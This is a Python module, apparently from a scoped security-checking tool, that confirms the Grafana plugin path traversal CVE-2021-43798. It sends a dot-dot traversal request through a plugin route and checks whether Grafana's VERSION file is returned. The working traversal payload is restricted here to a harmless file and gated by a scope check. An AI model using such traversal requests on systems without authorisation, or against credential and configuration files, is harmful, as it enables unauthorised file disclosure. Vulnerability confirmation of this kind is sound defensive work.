"""CVE-2021-43798 Grafana plugin path traversal — confirmation only.

Pilot module: NOT wired into CHECK_FUNCS or any route.

Proves: a plugin route plus dot-dot segments returns Grafana's own VERSION file,
i.e. the plugin handler serves files outside the plugin directory.

Deliberately does NOT: request /etc/passwd, configuration, database or
credential files. Only Grafana's public VERSION file is fetched, and only a
semantic-version line is inspected.
"""
from __future__ import annotations

import re

from dataclasses import replace

PLUGIN = "alertlist"
BASELINE_PATH = f"/public/plugins/{PLUGIN}/plugin.json"
PROBE_PATH = f"/public/plugins/{PLUGIN}/../../../../../VERSION"
_VERSION_LINE = re.compile(r"^\d+\.\d+\.\d+[0-9A-Za-z.+-]*$")


def _checks():
    from app import checks
    return checks


def _result(finding: dict, verdict: str, summary: str, exchanges, evidence: str = ""):
    c = _checks()
    tail = exchanges[-1] if exchanges else None
    return replace(
        c.CheckResult(verdict, summary, evidence, finding["hostname"], c._now()),
        request_line=tail.request_line if tail else "",
        response_excerpt=tail.response_excerpt if tail else "")


def check_grafana_traversal(finding: dict, inputs: dict, project):
    c = _checks()
    base = (inputs.get("url") or f"https://{finding['hostname']}/").strip()
    try:
        c._checked_host(base, project, finding["hostname"])
    except PermissionError as exc:
        return c.CheckResult("error", f"scope refusal: {exc}", "",
                             finding["hostname"], c._now())
    except ValueError as exc:
        return c.CheckResult("error", f"bad URL: {exc}", "",
                             finding["hostname"], c._now())

    root = base.rstrip("/")
    exchanges: list = []
    try:
        base_code, _, _ = c._http("GET", root + BASELINE_PATH,
                                  follow_redirects=False, capture=exchanges)
        probe_code, _, probe_body = c._http("GET", root + PROBE_PATH,
                                            follow_redirects=False,
                                            capture=exchanges)
    except (OSError, ValueError, TimeoutError) as exc:
        return _result(finding, "error", f"request failed: {exc}", exchanges)

    first_line = (probe_body or "").strip().splitlines()[0][:40] if (probe_body or "").strip() else ""
    version_like = bool(_VERSION_LINE.match(first_line))
    evidence = (f"plugin.json -> {base_code}; traversal VERSION -> {probe_code}; "
                f"first line {first_line!r} (version-shaped={version_like})")
    if probe_code == 200 and version_like:
        return _result(finding, "confirmed",
                       f"plugin route served the VERSION file ({first_line}) "
                       "through dot-dot segments — traversal past the plugin "
                       "directory",
                       exchanges, evidence)
    if base_code == 404:
        return _result(finding, "inconclusive",
                       "the baseline plugin route is absent, so a plugin-id "
                       "specific traversal cannot be ruled in or out",
                       exchanges, evidence)
    if probe_code in (401, 403, 404):
        return _result(finding, "not_found",
                       f"traversal path refused ({probe_code}) — plugin route "
                       "is confined to its directory",
                       exchanges, evidence)
    return _result(finding, "inconclusive",
                   "unexpected traversal response — a proxy may have normalised "
                   "the dot segments, review the evidence",
                   exchanges, evidence)
